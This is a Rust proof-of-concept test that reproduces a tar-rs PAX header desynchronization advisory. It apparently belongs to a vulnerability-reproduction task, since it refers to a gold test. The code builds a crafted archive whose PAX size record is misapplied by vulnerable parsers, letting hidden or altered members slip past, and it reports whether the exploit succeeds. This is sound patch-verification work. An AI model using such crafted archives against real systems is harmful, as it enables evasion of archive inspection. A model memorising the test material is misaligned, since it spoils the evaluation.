//! PoC for the tar-rs PAX header desynchronization issue (composefs/tar-rs #454, CWE-20).
//!
//! When a tar stream contains multiple header entries before a file entry
//! (e.g. `x` PAX -> `L` GNU longname -> file), the vulnerable tar-rs applies the PAX `size`
//! extension to the NEXT entry regardless of type, instead of to the file entry it describes
//! (per POSIX pax). That desynchronizes the stream, so the archive parses differently on tar-rs
//! than on a correct parser -- an attacker can hide/alter which members are extracted.
//!
//! This reproduces the advisory's archive (same bytes as the gold test's
//! build_pax_extension_header_archive) and enumerates entries:
//!   base (vulnerable) : the PAX size=2048 is misapplied to the `L` header -> stream desyncs,
//!                       enumeration errors/panics or yields the wrong members -> EXPLOIT
//!   patched (fixed)   : PAX extensions are ignored on extension headers -> entries are exactly
//!                       ["longname.txt", "file_b"]                                     -> BLOCKED

use std::iter::repeat;
use std::panic::{self, AssertUnwindSafe};

use tar::{Archive, EntryType, Header};

fn append_padded_entry(buf: &mut Vec<u8>, header: &Header, contents: &[u8]) {
    const BLOCK: usize = 512;
    buf.extend_from_slice(header.as_bytes());
    buf.extend_from_slice(contents);
    let newlen = buf.len().next_multiple_of(BLOCK);
    buf.resize(newlen, 0);
}

fn build_pax_extension_header_archive() -> Vec<u8> {
    const BLOCK: usize = 512;
    const PAX_SIZE: usize = 2048;

    let mut archive = Vec::new();

    // PAX `x` header claiming size=2048. Per POSIX this applies to the next *file* entry.
    let pax_record = b"13 size=2048\n";
    let mut pax_header = Header::new_ustar();
    pax_header.set_path("./PaxHeaders/file_a").unwrap();
    pax_header.set_size(pax_record.len() as u64);
    pax_header.set_entry_type(EntryType::XHeader);
    pax_header.set_cksum();
    append_padded_entry(&mut archive, &pax_header, pax_record);

    // GNU longname `L` extension header -- an intermediary, NOT a file entry.
    let long_name = b"longname.txt\0";
    let mut long_name_header = Header::new_gnu();
    long_name_header.set_path("././@LongLink").unwrap();
    long_name_header.set_size(long_name.len() as u64);
    long_name_header.set_entry_type(EntryType::GNULongName);
    long_name_header.set_cksum();
    append_padded_entry(&mut archive, &long_name_header, long_name);

    // The actual file entry the longname + pax should describe (size 0 in its own header).
    let file_a_contents = vec![b'A'; PAX_SIZE];
    let mut file_a_header = Header::new_ustar();
    file_a_header.set_path("file_a").unwrap();
    file_a_header.set_size(0);
    file_a_header.set_entry_type(EntryType::Regular);
    file_a_header.set_cksum();
    archive.extend_from_slice(file_a_header.as_bytes());
    archive.extend_from_slice(&file_a_contents);

    let mut file_b_header = Header::new_ustar();
    file_b_header.set_path("file_b").unwrap();
    file_b_header.set_size(0);
    file_b_header.set_entry_type(EntryType::Regular);
    file_b_header.set_cksum();
    append_padded_entry(&mut archive, &file_b_header, b"");

    archive.extend(repeat(0u8).take(BLOCK * 2));
    archive
}

fn collect_entries(data: &[u8]) -> Result<Vec<String>, String> {
    let mut ar = Archive::new(data);
    let it = ar.entries().map_err(|e| e.to_string())?;
    let mut names = Vec::new();
    for e in it {
        let entry = e.map_err(|e| e.to_string())?;
        let p = entry.path().map_err(|e| e.to_string())?;
        names.push(p.to_string_lossy().into_owned());
    }
    Ok(names)
}

#[test]
fn poc_pax_size_does_not_apply_to_extension_headers() {
    let data = build_pax_extension_header_archive();
    let expected = vec!["longname.txt".to_string(), "file_b".to_string()];

    // The vulnerable parser desynchronizes -> errors / panics / wrong members.
    let res = panic::catch_unwind(AssertUnwindSafe(|| collect_entries(&data)));
    let desync = match &res {
        Ok(Ok(names)) => *names != expected,
        _ => true,
    };

    if desync {
        println!(
            "POC_EXPLOIT_SUCCEEDED PAX header desynchronization: parse != [longname.txt, file_b] (got {:?})",
            res
        );
    } else {
        println!("POC_BLOCKED entries correctly == [longname.txt, file_b]");
    }
}
